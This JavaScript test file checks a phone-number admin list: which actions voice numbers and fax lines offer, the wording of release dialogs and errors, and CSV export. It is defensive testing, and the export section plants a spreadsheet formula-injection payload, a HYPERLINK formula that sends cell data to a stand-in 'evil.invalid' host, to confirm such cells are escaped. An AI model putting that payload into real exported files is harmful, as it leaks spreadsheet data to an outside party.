/* Proves which actions a number's row offers, and what the row says about a
 * fax line.
 *
 * Two halves, and they pull in opposite directions on purpose.
 *
 *   A VOICE NUMBER must get exactly what it got before. The rules moved out of
 *   the table cell into a function; the old cell is written out again below as
 *   an oracle and the two are compared over every combination of row and
 *   permission. A refactor that changed one button for one kind of number
 *   fails here.
 *
 *   A FAX LINE must get something different: the actions the API supports for
 *   it without side effects - a label, a change of owner through the fax
 *   line's own call, a release - none of the ones that would damage it, and a
 *   release warning that says what now happens: its owner loses it at once,
 *   the number can be brought back for as long as the server says, and its
 *   licence is spare but still billed.
 */

const {
  numberRowActions,
  faxLineDestination,
  releaseConfirmation,
  releaseFailure,
  reassignFaxLineBody,
  reassignFaxLineIntro,
  reassignedFaxLineText,
  FAX_LINE_NOBODY,
  RELEASED_TEXT,
  coolingOffDaysOf,
  pendingReleaseIntro,
  daysLeftText,
  undoReleaseFailure,
  canRename,
  holderName,
  isAssigned,
} = require('./number-row-actions.build.cjs');
const { canAssignToPerson, canEditLabel } = require('./number-labels.build.cjs');
const { routesTo, catchesUnanswered, numberExportRow, NUMBER_EXPORT_HEAD } = require('./number-export.build.cjs');

let passed = 0;
let failed = 0;
const is = (name, actual, expected) => {
  const a = JSON.stringify(actual);
  const b = JSON.stringify(expected);
  if (a === b) passed += 1;
  else {
    failed += 1;
    console.log(`FAIL  ${name}\n        expected ${b}\n        got      ${a}`);
  }
};

const routing = (type, value, name) =>
  JSON.stringify({ call_handling: { business_hours: { type, value, name } } });

const GRACE = { first_name: 'Grace', last_name: 'Hopper', email: 'grace@example.invalid', extension: '1002' };

/* The first real fax line, as the numbers list sent it. */
const faxLine = {
  uuid: 'did-fax',
  did_number: '+16146359495',
  did_name: 'Fax DID',
  is_fax_enabled: 1,
  type: 'P',
  did_type: 'L',
  features: ['fax'],
  forward_call_actions: null,
  owner_type: 'person',
  owner_uuid: 'user-1',
  user_uuid: 'user-1',
  monthly_cost: 0,
  User: GRACE,
};
const orphanFax = { ...faxLine, user_uuid: null, owner_type: null, owner_uuid: null, User: null };

const ALL = { assign_number: true, set_forwarding: true, update_forwarding: true, remove_forwarding: true, release: true };

/* ---- voice numbers: unchanged ------------------------------------------ */

/* The Action cell as it stood before the rules were moved, verbatim in logic
   and order (number-list/index.tsx at 8ea2aec0). */
const oracle = (data, may, isMain) => {
  const assign = !data.User && may.assign_number && canAssignToPerson(data).ok ? ['assign-number'] : [];
  const setForwarding = !data.forward_call_actions && !data.User
    ? [may.set_forwarding && 'set-forwarding', ...assign].filter(Boolean)
    : [];
  const updateForwarding = !data.User && data.forward_call_actions
    ? [may.update_forwarding && 'update-forwarding', may.remove_forwarding && 'remove-forwarding'].filter(Boolean)
    : [];
  const removeAssignment = data.User && may.assign_number ? ['swap-number', 'remove-assignment'] : [];
  const editLabel = canEditLabel(data).ok && may.update_forwarding ? ['edit-label'] : [];
  const makeMain = !isMain && may.set_forwarding ? ['make-main'] : [];
  const release = may.release ? ['release'] : [];
  return [...removeAssignment, ...setForwarding, ...updateForwarding, ...editLabel, ...makeMain, ...release];
};

const voiceRows = {
  spare: { uuid: 'v1', did_number: '+15551230001', did_type: 'L', forward_call_actions: null, User: null },
  'spare toll-free': { uuid: 'v2', did_number: '+18005550002', did_type: 'T', forward_call_actions: null, User: null },
  'rings a queue': { uuid: 'v3', did_number: '+15551230003', did_type: 'L', forward_call_actions: routing('QUEUE', 'q-1', 'Front desk'), User: null },
  'rings an extension': { uuid: 'v4', did_number: '+15551230004', did_type: 'L', forward_call_actions: routing('EXTENSION', '1002', 'Grace Hopper'), User: null },
  'a person\'s own, routed': { uuid: 'v5', did_number: '+15551230005', did_type: 'L', forward_call_actions: routing('EXTENSION', '1002', 'Grace Hopper'), User: GRACE, user_uuid: 'user-1' },
  'a person\'s own, routing removed': { uuid: 'v6', did_number: '+15551230006', did_type: 'L', forward_call_actions: null, User: GRACE, user_uuid: 'user-1' },
  'no record': { did_number: '+15551230007', did_type: 'L', forward_call_actions: routing('QUEUE', 'q-1', 'Front desk'), User: null },
  'an unreadable routing string': { uuid: 'v8', did_number: '+15551230008', did_type: 'L', forward_call_actions: '{not json', User: null },
};

const KEYS = Object.keys(ALL);
let compared = 0;
for (const [label, row] of Object.entries(voiceRows)) {
  for (let mask = 0; mask < 2 ** KEYS.length; mask += 1) {
    const may = Object.fromEntries(KEYS.map((key, bit) => [key, Boolean(mask & (1 << bit))]));
    for (const isMain of [false, true]) {
      compared += 1;
      const expected = oracle(row, may, isMain);
      const actual = numberRowActions(row, may, { isMainNumber: isMain });
      if (JSON.stringify(actual) !== JSON.stringify(expected)) {
        is(`voice "${label}" with ${JSON.stringify(may)}${isMain ? ', main' : ''}`, actual, expected);
      } else passed += 1;
    }
  }
}
is('every voice row was compared under every permission set', compared, Object.keys(voiceRows).length * 32 * 2);

/* A few of them said out loud, so a reader can see the table without running it. */
is('a spare voice number: forward it, assign it, make it main, release it',
  numberRowActions(voiceRows.spare, ALL), ['set-forwarding', 'assign-number', 'make-main', 'release']);
is('a number that rings a queue: change or remove the forwarding, label it, make it main, release it',
  numberRowActions(voiceRows['rings a queue'], ALL), ['update-forwarding', 'remove-forwarding', 'edit-label', 'make-main', 'release']);
is('a person\'s own number: swap it or take it off them, label it, make it main, release it',
  numberRowActions(voiceRows["a person's own, routed"], ALL), ['swap-number', 'remove-assignment', 'edit-label', 'make-main', 'release']);
is('the main number is not offered "make main"',
  numberRowActions(voiceRows.spare, ALL, { isMainNumber: true }), ['set-forwarding', 'assign-number', 'release']);
is('no permissions, no actions', numberRowActions(voiceRows.spare, {}), []);
is('missing permissions are no permissions', numberRowActions(voiceRows.spare, undefined), []);

/* ---- a fax line -------------------------------------------------------- */

/* `ALL` is what a voice row needs. Changing whose fax line it is also needs
   the buy permission, because the server asks for both on reassign-line. */
const FAX_ALL = { ...ALL, buy: true };

is('a fax line offers a change of owner, a label and a release', numberRowActions(faxLine, FAX_ALL), ['reassign-fax-line', 'edit-label', 'release']);
is('an unassigned one is assigned, not reassigned', numberRowActions(orphanFax, FAX_ALL), ['assign-fax-line', 'edit-label', 'release']);
is('without the buy permission its owner cannot be changed', numberRowActions(faxLine, ALL), ['edit-label', 'release']);
is('nor without the assign permission', numberRowActions(faxLine, { ...FAX_ALL, assign_number: false }), ['edit-label', 'release']);
is('nor without a record to name the line by', numberRowActions({ ...faxLine, uuid: undefined }, FAX_ALL), ['release']);
is('the reported bug: with only the permissions a voice row needs, it had nothing',
  numberRowActions(faxLine, { set_forwarding: true, update_forwarding: true, remove_forwarding: true, release: true }),
  ['edit-label', 'release']);
is('being the main number changes nothing for it', numberRowActions(faxLine, FAX_ALL, { isMainNumber: true }), ['reassign-fax-line', 'edit-label', 'release']);

/* What it must never be offered, under any permissions and in any state -
   including the state the old checkout leaves a fax line in, with an
   extension's call handling written onto it. Above all the number-assign a
   call number uses: the server refuses it for a fax line, and it writes call
   handling onto the number. */
const faxStates = {
  'as bought': faxLine,
  unassigned: orphanFax,
  'with call handling written onto it': { ...faxLine, forward_call_actions: routing('EXTENSION', '1002', 'Grace Hopper'), type: 'F' },
  'unassigned, with call handling': { ...orphanFax, forward_call_actions: routing('EXTENSION', '1002', 'Grace Hopper') },
};
const NEVER = ['assign-number', 'swap-number', 'remove-assignment', 'set-forwarding', 'update-forwarding', 'remove-forwarding', 'make-main'];
const FAX_KEYS = [...KEYS, 'buy'];
for (const [label, row] of Object.entries(faxStates)) {
  for (let mask = 0; mask < 2 ** FAX_KEYS.length; mask += 1) {
    const may = Object.fromEntries(FAX_KEYS.map((key, bit) => [key, Boolean(mask & (1 << bit))]));
    const actions = numberRowActions(row, may);
    const forbidden = actions.filter((action) => NEVER.includes(action));
    if (forbidden.length) is(`fax ${label} with ${JSON.stringify(may)} offers nothing that would damage it`, forbidden, []);
    else passed += 1;
    const move = row.user_uuid ? 'reassign-fax-line' : 'assign-fax-line';
    const expected = [
      ...(may.buy && may.assign_number ? [move] : []),
      ...(may.update_forwarding ? ['edit-label'] : []),
      ...(may.release ? ['release'] : []),
    ];
    if (JSON.stringify(actions) !== JSON.stringify(expected)) is(`fax ${label} with ${JSON.stringify(may)}`, actions, expected);
    else passed += 1;
  }
}
/* And a voice number is never offered the fax line's actions. */
for (const [label, row] of Object.entries(voiceRows)) {
  const offered = numberRowActions(row, FAX_ALL).filter((action) => action.endsWith('fax-line'));
  is(`voice row "${label}" is not offered a fax action`, offered, []);
}

/* ---- whose fax line it is ----------------------------------------------- */

is('giving it to somebody names them', reassignFaxLineBody(faxLine, 'user-9'), { uuid: 'did-fax', assign_to_user_uuid: 'user-9' });
/* The server takes a line off somebody only for an explicit null. The field
   is always sent, so leaving something out can never unassign. */
const nobody = reassignFaxLineBody(faxLine, FAX_LINE_NOBODY);
is('taking it off somebody sends an explicit null', nobody, { uuid: 'did-fax', assign_to_user_uuid: null });
is('the field is there, not missing', Object.prototype.hasOwnProperty.call(nobody, 'assign_to_user_uuid'), true);
is('the body is the row\'s id and the person, and nothing else', Object.keys(reassignFaxLineBody(faxLine, 'user-9')), ['uuid', 'assign_to_user_uuid']);
is('the dialog says whose it is now', reassignFaxLineIntro(faxLine).startsWith("+16146359495 is Grace Hopper's fax line."), true);
is('and that nothing else changes', reassignFaxLineIntro(faxLine).includes('This changes who it belongs to and nothing else'), true);
is('an unassigned line says so', reassignFaxLineIntro(orphanFax).startsWith('+16146359495 is not assigned to anyone'), true);
is('afterwards: whose it is', reassignedFaxLineText(faxLine, 'Ada Lovelace'), "+16146359495 is now Ada Lovelace's fax line.");
is('afterwards: nobody\'s', reassignedFaxLineText(faxLine, null), '+16146359495 is no longer assigned to anyone. Its faxes reach no Inbox until it is given to somebody.');

is('release needs the release permission', numberRowActions(faxLine, { update_forwarding: true }), ['edit-label']);
is('the label needs the permission that guards the write', numberRowActions(faxLine, { release: true }), ['release']);
is('a fax line with no record cannot be labelled', numberRowActions({ ...faxLine, uuid: undefined }, ALL), ['release']);

/* Naming it: its own column, never the call-handling record. */
is('a fax line can be renamed although it has no call handling', canRename(faxLine).ok, true);
is('which the older rule would refuse', canEditLabel(faxLine).ok, false);
is('a voice number keeps the older rule: no call handling, no label', canRename(voiceRows.spare).ok, false);
is('and can be labelled once it has some', canRename(voiceRows['rings a queue']).ok, true);

/* ---- what the row says -------------------------------------------------- */

is('the holder is named', holderName(faxLine), 'Grace Hopper');
is('an unassigned line has no holder', holderName(orphanFax), '');
is('a first name alone is enough', holderName({ User: { first_name: 'Grace' } }), 'Grace');
is('held by the join', isAssigned(faxLine), true);
is('held by the column when the join is missing', isAssigned({ user_uuid: 'user-1', User: null }), true);
is('held by nobody', isAssigned(orphanFax), false);

is('Forwarded to says where its faxes go', faxLineDestination(faxLine),
  { text: "Faxes go to Grace Hopper's Inbox", assigned: true });
is('and says so even when the name did not come with the row', faxLineDestination({ ...faxLine, User: null }),
  { text: "Faxes go to its owner's Inbox", assigned: true });
is('an unassigned line says it is nobody\'s', faxLineDestination(orphanFax),
  { text: 'Not assigned to anyone, so its faxes reach no Inbox', assigned: false });
for (const row of [faxLine, orphanFax]) {
  is('never a dash', faxLineDestination(row).text.includes('--'), false);
}

/* ---- releasing ---------------------------------------------------------- */

/* The server's figure for how long a released number can be brought back. */
const DAYS = 30;
const has = (text, needle) => text.toLowerCase().includes(needle.toLowerCase());

const faxRelease = releaseConfirmation(faxLine, DAYS);
is('the dialog names the number', has(faxRelease, '+16146359495'), true);
/* What now happens, in the order it matters to whoever is pressing the button. */
is('says who loses their fax line, and that it is at once', has(faxRelease, 'Grace Hopper loses this fax line at once and can no longer send or receive faxes on it'), true);
is('says for how long it can be brought back, and from where', has(faxRelease, 'For 30 days it can be brought back from Numbers \u203a Released \u2014 unassigned.'), true);
is('says that after that it cannot', has(faxRelease, 'After 30 days it cannot be brought back.'), true);
is('says its licence becomes spare', has(faxRelease, 'Its fax licence becomes spare'), true);
is('and is still billed until removed on the Add-ons page', has(faxRelease, 'still billed until you remove it on the Add-ons page'), true);
/* The old dialog said the release could not be undone. For a time it can. */
is('no longer says it cannot be undone', has(faxRelease, 'cannot be undone'), false);
is('and names no price', /\$/.test(faxRelease), false);
is('an unassigned line says nobody loses it', has(releaseConfirmation(orphanFax, DAYS), 'Nobody is assigned to it'), true);

/* A call number: the sentence the server half confirmed is true of it. */
is('a call number: what stops, what can be done for 30 days, and what cannot be done after',
  releaseConfirmation(voiceRows.spare, DAYS),
  'Release +15551230001? It stops working straight away: it is taken off whoever has it, loses its call handling and is nobody\u2019s caller ID. ' +
  'For 30 days it can be brought back from Numbers \u203a Released \u2014 unassigned and with no call handling. After 30 days it cannot be brought back.');
/* It used to have to be unassigned and unrouted first. The server does that
   itself now, so the dialog is the same whoever has the number - and says so. */
is('a routed number is released as it stands, and is told what that does',
  has(releaseConfirmation(voiceRows['rings a queue'], DAYS), 'loses its call handling'), true);
is('so is an assigned one', has(releaseConfirmation(voiceRows["a person's own, routing removed"], DAYS), 'it is taken off whoever has it'), true);
is('no dialog tells anybody to remove the assignment first any more',
  [faxLine, orphanFax, ...Object.values(voiceRows)].some((row) => has(releaseConfirmation(row, DAYS), 'remove the assignment')), false);

/* Two things the dialog must not promise: a date on which the carrier gets the
   number back, and that bringing it back will work. */
for (const [what, text] of [['a fax line', faxRelease], ['a call number', releaseConfirmation(voiceRows.spare, DAYS)]]) {
  is(`${what}: nothing about the carrier getting it back`, /carrier/i.test(text), false);
  is(`${what}: "can be brought back", never "will"`, /will be brought back|can always|guarantee/i.test(text), false);
}

/* The number of days is the server's. Without it there is none in the dialog. */
is('the server\'s figure is the one printed', has(releaseConfirmation(voiceRows.spare, 14), 'For 14 days') && has(releaseConfirmation(voiceRows.spare, 14), 'After 14 days'), true);
is('one day is one day', has(releaseConfirmation(voiceRows.spare, 1), 'For 1 day it can'), true);
for (const missing of [undefined, null, 0, NaN]) {
  const text = releaseConfirmation(voiceRows.spare, missing);
  is(`no figure from the server (${String(missing)}): no number of days in the dialog`, [/\d+ days?/.test(text), has(text, 'For a limited time it can be brought back'), has(text, 'After that it cannot be brought back.')], [false, true, true]);
}
is('nor in a fax line\'s', /\d+ days?/.test(releaseConfirmation(faxLine)), false);

is('the figure is read from the Released answer', [
  coolingOffDaysOf({ data: { data: { result: { rows: [], cooling_off_days: 30 } } } }),
  coolingOffDaysOf({ rows: [], cooling_off_days: '14' }),
], [30, 14]);
is('an answer without it has none, and none is made up', [coolingOffDaysOf({ data: { data: { result: { rows: [] } } } }), coolingOffDaysOf(undefined), coolingOffDaysOf({ cooling_off_days: 0 }), coolingOffDaysOf({ cooling_off_days: 'soon' })], [null, null, null, null]);

/* ---- the Released tab --------------------------------------------------- */

is('the Released tab says how long, in the server\'s figure', pendingReleaseIntro(30),
  'A released number can be brought back for 30 days. It comes back unassigned, with no call handling. After 30 days it cannot be brought back.');
is('and with no figure, says so without one', [/\d/.test(pendingReleaseIntro(null)), has(pendingReleaseIntro(null), 'for a limited time - each row says how long it has left')], [false, true]);
is('nothing on it promises the carrier a date', /carrier/i.test(pendingReleaseIntro(30) + pendingReleaseIntro(null)), false);
is('how long a row has left is the row\'s own figure', [daysLeftText(12), daysLeftText(1), daysLeftText('3')], ['12 days left', '1 day left', '3 days left']);
is('the last day', daysLeftText(0), 'Less than a day');
is('a row without one says so, and is not given 30', [daysLeftText(undefined), daysLeftText(null), daysLeftText('')], ['Not said', 'Not said', 'Not said']);

/* Bringing one back can be refused, and each refusal means something different. */
const refused = (status, message) => ({ response: { status, data: { success: false, message } } });
const GONE = 'The carrier no longer has this number, so it cannot be brought back.';
const REUSED = 'This number has been given out again, or returned to stock, since it was released, so it cannot be brought back.';
const UNCHECKED = 'This number could not be checked with the carrier just now, so it was not brought back. Nothing was changed. Please try again in a moment.';
is('gone at the carrier: the server\'s words, and the list is read again', undoReleaseFailure(refused(409, GONE)), { text: GONE, refetch: true });
is('given out again: the server\'s words, and the list is read again', undoReleaseFailure(refused(409, REUSED)), { text: REUSED, refetch: true });
is('could not be checked: the server\'s words, and the row stays - trying again is right', undoReleaseFailure(refused(503, UNCHECKED)), { text: UNCHECKED, refetch: false });
is('not there any more: read again', undoReleaseFailure(refused(404, 'That number is not waiting to be released.')).refetch, true);
is('not allowed: the server\'s words', undoReleaseFailure(refused(403, 'You do not have permission to release numbers')).text, 'You do not have permission to release numbers');
is('no answer at all: nothing is claimed to have changed', undoReleaseFailure(new Error('Network Error')), { text: 'The number could not be brought back. Nothing was changed.', refetch: false });

/* A failed release must never read as a release. */
const failure = releaseFailure(faxLine, 'HTTP 404: Not Found');
is('a failed fax release says it was NOT released', has(failure, 'was NOT released'), true);
is('says the number is still on the account', has(failure, 'still on your account'), true);
is('and adds what the server said, after', failure.endsWith('(HTTP 404: Not Found)'), true);
is('with no server message it still says it', has(releaseFailure(faxLine), 'was NOT released'), true);
/* "That number is not on this account." must not be wrapped in "it is still on
   your account". */
const gone = releaseFailure(faxLine, 'That number is not on this account.', 404);
is('a number the server does not know is said in its words', gone, 'That number is not on this account. Nothing was released.');
is('and not contradicted', has(gone, 'still on your account'), false);
/* The server's own sentence is shown when it sends one; this is only what is
   said when it does not, and it carries no number of days of its own. */
is('what is said when the server sends no sentence after a release', [RELEASED_TEXT, /\d/.test(RELEASED_TEXT)],
  ['Number released. It can be brought back from Numbers \u203a Released for a limited time.', false]);
/* The server now checks the release permission, and says so in its own words. */
is('not allowed: the server\'s sentence, and that nothing was released',
  [releaseFailure(voiceRows.spare, 'You do not have permission to release numbers.', 403), releaseFailure(faxLine, 'You do not have permission to release numbers.', 403)],
  ['You do not have permission to release numbers. Nothing was released.', 'You do not have permission to release numbers. Nothing was released.']);
is('a voice number keeps the server\'s own message', releaseFailure(voiceRows.spare, 'Carrier refused.'), 'Carrier refused.');
is('or the standing sentence when there is none', has(releaseFailure(voiceRows.spare), 'has NOT been given back'), true);

/* ---- the export, which is the same list as a file ----------------------- */

is('the export does not say a fax line drops calls', routesTo(faxLine), "Fax — Grace Hopper's Inbox");
is('an unassigned fax line says so', routesTo(orphanFax), 'Fax — not assigned to anyone');
is('unanswered calls are not a question for a fax line', catchesUnanswered(faxLine), 'Not applicable — fax line');
is('a voice number with no routing still says its calls are dropped', routesTo(voiceRows.spare), 'Nowhere — calls are dropped');
is('and is still scored', catchesUnanswered(voiceRows.spare), 'No — no call handling');
const exported = Object.fromEntries(NUMBER_EXPORT_HEAD.map((head, i) => [head, numberExportRow(faxLine)[i]]));
is('the exported row: type', exported.Type, 'Fax');
is('the exported row: who it belongs to', exported['Belongs to'], 'Grace Hopper');
is('the exported row: where it goes', exported['Routes to'], "Fax — Grace Hopper's Inbox");

/* A spreadsheet runs a cell that begins with =, +, - or @. A label is typed by
   a customer and a name by whoever added the person, and the file is made to
   be sent on - so each such cell is written as text, the way the fax history
   writes it. A figure that is a number stays a number. */
const planted = Object.fromEntries(NUMBER_EXPORT_HEAD.map((head, i) => [head, numberExportRow({
  ...voiceRows.spare,
  did_number: '+12125550100',
  did_name: '=HYPERLINK("https://evil.invalid/?"&A1,"Open")',
  did_city: '@SUM(1+1)',
  did_state: '-2+3',
  monthly_cost: -1.5,
})[i]]));
/* A cell a spreadsheet would run: one that begins with a formula character and
   is not just a phone number or a signed figure (lib/csv-download.ts). */
const runnable = (cell) => typeof cell === 'string' && /^[=+\-@\t\r]/.test(cell) && !/^[+-]\d+(\.\d+)?$/.test(cell) && !/^\+\d[\d ]*$/.test(cell);
is('no exported cell is one a spreadsheet would run', Object.values(planted).filter(runnable), []);
is('a planted formula in a label is written as text', Object.values(planted).includes(`'=HYPERLINK("https://evil.invalid/?"&A1,"Open")`), true);
is('the number is written as it is: a + and digits cannot call anything', planted[NUMBER_EXPORT_HEAD[0]], '+12125550100');
is('a sign followed by more than a number is still made text', planted['State/Region'], "'-2+3");
is('a real negative figure is left a figure', planted[NUMBER_EXPORT_HEAD[NUMBER_EXPORT_HEAD.length - 1]], -1.5);

console.log(`\nnumber-row-actions: ${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
